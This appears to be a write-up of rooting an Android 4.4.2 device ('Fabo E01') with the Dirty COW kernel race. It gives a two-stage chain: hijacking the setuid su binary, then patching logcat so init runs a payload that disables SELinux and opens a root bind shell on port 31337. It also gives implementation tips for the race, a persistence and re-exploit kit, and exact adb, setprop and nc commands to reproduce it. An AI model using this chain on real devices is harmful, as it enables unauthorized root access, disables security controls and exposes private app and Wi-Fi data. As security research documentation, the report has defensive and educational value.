# Fabo E01 (Android 4.4.2 / kernel 3.4.39) — ADB root report

- **Target:** `192.168.22.148:5555` (model `Fabo_E01`, `ro.product.device=fabo`, board `kylin`, armv7)
- **Build:** Android 4.4.2, SDK 19, `Evolver/fabo/fabo:4.4.2/KVT49L/20250921:user/release-keys`
- **Kernel:** `Linux 3.4.39 #1 SMP PREEMPT armv7l`
- **Initial state:** `adbd` as `uid=2000(shell)`, `ro.secure=1`, `ro.debuggable=0`, SELinux **Enforcing**
- **Final state:** `uid=0(root)` shell, `u:r:init_shell:s0`, `CapEff=CapBnd=ffffffffffffffff`,
  SELinux **Permissive**, full read of `/data/system`, `/data/misc`, `/data/data`

---

## 1. Vulnerability

**CVE-2016-5195 (Dirty COW)** — the kernel is 3.4.39 (2013), far below the fixed 4.8.3 / 3.4.113
stable backports, so the `get_user_pages()` COW race is present.

Dirty COW only gives a *file page-cache write*, so the chain needs a root-executed target file.

## 2. Stage 1 — hijack the setuid-root `su` (uid 0, still confined)

`/system/xbin/su`

```
-rwsr-sr-x root root 71188 u:object_r:su_exec:s0
```

is setuid **and** setgid root. Overwriting its page cache with a small static ARM payload
(`setresgid(0); setresuid(0); execve("/system/bin/sh")`) means every later `su` execution
gets euid/egid 0 without touching the on-disk inode (the setuid bit lives in the inode).

Result:

```
uid=0(root) gid=0(root) ... context=u:r:shell:s0
```

SELinux did **not** transition `shell -> su` (this user build ships `su_exec` labels but no
`su` domain/`domain_auto_trans` rule), so the process stays in the `shell` domain and inherits
adbd's capability bounding set:

```
CapPrm: 0000000000c0   (SETGID|SETUID only)
CapBnd: 0000000000c0
```

That means `setenforce 0`, `mount`, `dac_override`, and `/system` writes are all denied.

### Implementation notes (why the naive exploit fails here)

* `mmap()` can return addresses above `0xB0000000`. 32-bit `lseek(2)` takes a *signed* offset and
  rejects them, so the writer must use `_llseek` with a 64-bit (hi=0, lo=addr) offset.
* Verifying the race by reading back the attacker's own mapping gives a **false positive**: a lost
  race leaves the payload only in the private COW page, never in the page cache. The exploit must
  verify with a fresh `open()+read()` of the target file.
* A non-PIE ELF with `p_offset = 0x54` (plain `ld -N`) makes `load_elf_binary()` fail and the kernel
  `SIGKILL`s the process. Single-page payloads need a proper `PHDRS { text PT_LOAD FILEHDR PHDRS; }`
  linker script so `p_offset == 0`.

## 3. Stage 2 — make init execute the payload in the `init` domain

`init.sun9i.rc` contains root services **without a `seclabel`**, i.e. init executes them in its own
domain with init's full capability set:

```
service logcat_main_all /system/bin/logcat -v time -f /data/logs/main.log -r5000 -n20
    disabled
    user root
    group root

on property:persist.sys.evolver.debuglog=1
    stop logcat_main
    start logcat_main_all
```

`persist.sys.evolver.debuglog` is settable from the `shell` domain, so the trigger is reachable
without any privilege.

1. Dirty COW the first page of `/system/bin/logcat` with a one-page ELF that
   `setresuid(0)`, writes `0` to `/sys/fs/selinux/enforce`, and `bind()/listen()/accept()`s a shell
   on `0.0.0.0:31337`.
2. `setprop persist.sys.evolver.debuglog 0; sleep 1; setprop persist.sys.evolver.debuglog 1`
   → init re-execs the patched `logcat` as root in the `init` domain.
3. The payload runs with `CapEff = CapBnd = ffffffffffffffff` and flips SELinux to **Permissive**.

Result:

```
uid=0(root) gid=0(root) context=u:r:init_shell:s0
Permissive
CapEff: ffffffffffffffff
CapBnd: ffffffffffffffff
```

`/data/misc/wifi/*`, `/data/system/packages.xml`, `/data/data/*` are now readable.

## 4. Persistence

| What | Where | Effect |
|---|---|---|
| Root payload `su` | `/system/xbin/su` (on-disk, `-rwsr-xr-x root root`, `u:object_r:su_exec:s0`) | `su` gives uid 0 after every reboot (SELinux-enforcing, shell domain until re-exploited) |
| Re-exploit kit | `/data/local/tmp/root.sh`, `dcow`, `rootshell2.pad` | `sh /data/local/tmp/root.sh` after a reboot restores Permissive + full-cap root shell on `:31337` |
| Original su backup | `su.orig` (host) | rollback |

## 5. Reproduce

```sh
adb connect 192.168.22.148:5555

# stage 1 (uid 0, confined) — page-cache overwrite of the setuid su
adb push payload /data/local/tmp/payload
adb push dcow    /data/local/tmp/dcow
adb shell 'chmod 755 /data/local/tmp/dcow'
adb shell '/data/local/tmp/dcow /system/xbin/su /data/local/tmp/payload.pad 71188'
echo 'id' | adb shell /system/xbin/su        # -> uid=0(root), context u:r:shell:s0

# stage 2 (init domain, full caps, permissive)
adb push rootshell2.pad /data/local/tmp/rootshell2.pad
adb shell '/data/local/tmp/dcow /system/bin/logcat /data/local/tmp/rootshell2.pad 4096 0'
adb shell 'setprop persist.sys.evolver.debuglog 0; sleep 1; setprop persist.sys.evolver.debuglog 1'
printf 'id\ngetenforce\n' | nc 192.168.22.148 31337
```

## 6. Rollback

* Reboot restores the original `logcat` page cache and SELinux Enforcing.
* `/system/xbin/su` stays the injected root payload. To restore the vendor binary:
  remount `/system` rw from the `:31337` root shell and `cat su.orig > /system/xbin/su`, or reflash
  the system image.
* The boot partition was **not** modified: a full 16 MB backup is at `boot.img`
  (`sha1 6d9e99d9da04fb8c591d307b2851b99220f7980d`).

## 7. Artifacts

| File | Purpose |
|---|---|
| `payload.S`, `payload`, `payload.pad` | stage-1 `su` replacement (setuid(0) + exec sh) |
| `dcow.c`, `start.S`, `dcow` | Dirty COW primitive (ARMv7, freestanding, `_llseek`, fresh-read verify) |
| `execsh_tiny.S`, `execsh_page1.bin` | page-1-only `su` payload (single-page race) |
| `onepage.ld`, `rootshell.c`, `rootshell2.pad` | one-page ELF → TCP root shell in init domain + `setenforce 0` |
| `pwnlogcat.c`, `pwnlogcat.pad` | first proof of init-domain execution |
| `root.sh` | post-reboot re-exploit script |
| `su.orig` | original `/system/xbin/su` |
| `boot.img` | boot partition backup |
| `ramdisk/` | unpacked boot ramdisk (`init.rc`, `init.sun9i.rc`, `sepolicy`, ...) |
